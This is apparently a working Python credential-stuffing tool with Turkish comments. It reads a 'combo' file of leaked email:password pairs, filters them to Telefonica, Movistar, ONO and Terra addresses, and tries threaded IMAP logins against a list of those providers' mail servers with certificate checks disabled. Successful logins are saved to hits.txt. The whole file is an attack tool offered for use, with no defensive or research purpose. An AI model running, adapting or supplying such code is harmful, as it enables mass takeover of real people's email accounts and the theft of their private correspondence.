import os
import sys
import ssl
import socket
import imaplib
import subprocess
import threading
import queue
from pathlib import Path
from datetime import datetime

# ═══════════════════════════════════════════════════════════════
#  OTOMATİK PIP KURULUMU
# ═══════════════════════════════════════════════════════════════
def auto_install():
    for pkg in ["colorama"]:
        try:
            __import__(pkg)
        except ImportError:
            print(f"[*] {pkg} kuruluyor...")
            try:
                subprocess.check_call(
                    [sys.executable, "-m", "pip", "install", pkg],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
                )
            except Exception:
                pass

auto_install()

from colorama import init, Fore, Style
init(autoreset=True)

C_HIT   = Fore.GREEN
C_BAD   = Fore.RED
C_WARN  = Fore.YELLOW
C_INFO  = Fore.CYAN
C_DIM   = Fore.LIGHTBLACK_EX
C_END   = Style.RESET_ALL

# ═══════════════════════════════════════════════════════════════
#  TELEFONICA / MOVISTAR IMAP SUNUCULARI
# ═══════════════════════════════════════════════════════════════
TELEFONICA_HOSTS = [
    ("imap.telefonica.net", 993),
    ("imap.movistar.es", 993),
    ("imap.movistar.com", 993),
    ("imap.telefonica.es", 993),
    ("mail.telefonica.net", 993),
    ("pop.telefonica.net", 995),     # POP3 alternatif
    ("imap.ono.com", 993),           # Eski ONO
    ("imap.terra.es", 993),          # Eski Terra
]

# ═══════════════════════════════════════════════════════════════
#  GLOBALLER
# ═══════════════════════════════════════════════════════════════
lock = threading.Lock()
checked = 0
hits = 0
bads = 0
fails = 0
log_lines = []
RESULTS_DIR = None
HITS_FILE = None
LOG_FILE = None

def log(msg):
    """Ekrana yaz + dosyaya kaydet."""
    with lock:
        print(msg)
        log_lines.append(msg)
        if LOG_FILE:
            try:
                with open(LOG_FILE, "a", encoding="utf-8") as f:
                    f.write(msg + "\n")
            except Exception:
                pass

# ═══════════════════════════════════════════════════════════════
#  TKINTER DOSYA SEÇİCİ
# ═══════════════════════════════════════════════════════════════
def pick_file():
    try:
        import tkinter as tk
        from tkinter import filedialog
        root = tk.Tk()
        root.withdraw()
        root.attributes("-topmost", True)
        path = filedialog.askopenfilename(
            title="Telefonica combo dosyasını seç",
            filetypes=[("Text", "*.txt"), ("Tümü", "*.*")]
        )
        root.destroy()
        return path or None
    except Exception as e:
        print(f"{C_BAD}✘ Tkinter hatası: {e}{C_END}")
        return None

# ═══════════════════════════════════════════════════════════════
#  IMAP DENEME
# ═══════════════════════════════════════════════════════════════
def try_imap(host, port, email, pw):
    """Tek bir sunucuda login dener. (status, detail) döner."""
    try:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE

        with imaplib.IMAP4_SSL(host, port, ssl_context=ctx, timeout=10) as imap:
            try:
                imap.login(email, pw)
            except imaplib.IMAP4.error as e:
                txt = str(e).upper()
                if any(x in txt for x in ("AUTHENTICATIONFAILED", "INVALID", "LOGIN FAILED", "AUTH FAILED")):
                    return ("BAD", f"auth: {str(e)[:80]}")
                if any(x in txt for x in ("LOCKED", "DISABLED", "BLOCKED")):
                    return ("BAD", f"locked: {str(e)[:80]}")
                return ("BAD", f"imap err: {str(e)[:80]}")
            # Login başarılı
            try:
                imap.logout()
            except Exception:
                pass
            return ("HIT", "login ok")
    except socket.timeout:
        return ("FAIL", "timeout")
    except ssl.SSLError as e:
        return ("FAIL", f"ssl: {str(e)[:60]}")
    except socket.gaierror:
        return ("FAIL", "dns: no such host")
    except ConnectionRefusedError:
        return ("FAIL", "connection refused")
    except OSError as e:
        return ("FAIL", f"os: {str(e)[:60]}")
    except Exception as e:
        return ("FAIL", f"{type(e).__name__}: {str(e)[:60]}")

# ═══════════════════════════════════════════════════════════════
#  TELEFONICA HESABI KONTROL (TÜM SUNUCULARI DENE)
# ═══════════════════════════════════════════════════════════════
def check_telefonica(email, pw):
    global checked, hits, bads, fails

    email_low = email.lower()
    if not any(x in email_low for x in ("@telefonica.net", "@movistar.es", "@movistar.com", "@ono.com", "@terra.es")):
        with lock:
            fails += 1
            checked += 1
        log(f"{C_WARN}◇ SKIP{C_END}  {email} (telefonica/movistar değil)")
        return

    log(f"\n{C_INFO}▶ {email}{C_END}")

    found_hit = False
    tried = 0

    for host, port in TELEFONICA_HOSTS:
        tried += 1
        status, detail = try_imap(host, port, email, pw)

        if status == "HIT":
            found_hit = True
            with lock:
                hits += 1
                checked += 1
            log(f"  {C_HIT}✔ HIT{C_END}  {host}:{port}  │ {detail}")
            with lock:
                if HITS_FILE:
                    try:
                        with open(HITS_FILE, "a", encoding="utf-8") as f:
                            f.write(f"{email}:{pw} | {host}:{port}\n")
                    except Exception:
                        pass
            break
        elif status == "BAD":
            log(f"  {C_BAD}✘ BAD{C_END}  {host}:{port}  │ {detail}")
        else:
            log(f"  {C_WARN}◇ FAIL{C_END} {host}:{port}  │ {detail}")

    if not found_hit:
        # Tüm sunucularda BAD/FAIL. Eğer en az bir BAD varsa, şifre yanlış
        with lock:
            bads += 1
            checked += 1

# ═══════════════════════════════════════════════════════════════
#  WORKER
# ═══════════════════════════════════════════════════════════════
def worker(q):
    while True:
        try:
            combo = q.get_nowait()
        except queue.Empty:
            return
        if ":" not in combo:
            continue
        email, pw = combo.split(":", 1)
        email, pw = email.strip(), pw.strip()
        try:
            check_telefonica(email, pw)
        except Exception as e:
            with lock:
                fails += 1
                checked += 1
            log(f"{C_WARN}◇ FAIL{C_END}  {email}  │ uncaught: {e}")

# ═══════════════════════════════════════════════════════════════
#  MAIN
# ═══════════════════════════════════════════════════════════════
def main():
    global checked, hits, bads, fails, RESULTS_DIR, HITS_FILE, LOG_FILE

    os.system("cls" if os.name == "nt" else "clear")
    print(f"{C_INFO}{'═'*65}{C_END}")
    print(f"{C_INFO}  TELEFONICA / MOVISTAR IMAP CHECKER{C_END}")
    print(f"{C_INFO}  Sunucular: {len(TELEFONICA_HOSTS)} adet denenir{C_END}")
    print(f"{C_INFO}{'═'*65}{C_END}\n")

    path = pick_file()
    if not path or not Path(path).exists():
        print(f"{C_BAD}✘ Dosya seçilmedi veya bulunamadı{C_END}")
        return

    lines = Path(path).read_text(encoding="utf-8", errors="ignore").splitlines()
    combos = [ln.strip() for ln in lines if ln.strip() and ":" in ln]

    if not combos:
        print(f"{C_BAD}✘ Geçerli combo yok{C_END}")
        return

    # Filtrele
    filtered = [
        c for c in combos
        if c.split(":", 1)[0].split("@", 1)[-1].lower() in (
            "telefonica.net", "movistar.es", "movistar.com", "ono.com", "terra.es"
        )
    ]
    print(f"{C_INFO}Toplam combo: {len(combos)} │ Telefonica/Movistar: {len(filtered)}{C_END}\n")

    if not filtered:
        print(f"{C_WARN}⚠ Filtrelenmiş combo yok{C_END}")
        return

    try:
        t = int(input(f"{C_INFO}Thread sayısı [10]: {C_END}").strip() or "10")
        threads = max(1, min(t, 50))
    except ValueError:
        threads = 10

    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    RESULTS_DIR = Path(f"telefonica_results_{stamp}")
    RESULTS_DIR.mkdir(exist_ok=True)
    HITS_FILE = RESULTS_DIR / "hits.txt"
    LOG_FILE = RESULTS_DIR / "log.txt"

    log(f"{C_INFO}[*] Başladı: {stamp}{C_END}")
    log(f"{C_INFO}[*] Thread: {threads} | Sunucu: {len(TELEFONICA_HOSTS)}{C_END}\n")

    q = queue.Queue()
    for c in filtered:
        q.put(c)

    ts = []
    for _ in range(threads):
        t = threading.Thread(target=worker, args=(q,), daemon=True)
        t.start()
        ts.append(t)
    for t in ts:
        t.join()

    print(f"\n{C_INFO}{'═'*65}{C_END}")
    print(f"{C_HIT}✔ HIT{C_END}   : {hits}")
    print(f"{C_BAD}✘ BAD{C_END}   : {bads}")
    print(f"{C_WARN}◇ FAIL{C_END}  : {fails}")
    print(f"{C_INFO}Toplam{C_END} : {checked}")
    print(f"{C_INFO}Klasör{C_END} : {RESULTS_DIR}")
    print(f"{C_INFO}{'═'*65}{C_END}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{C_WARN}İptal edildi{C_END}")
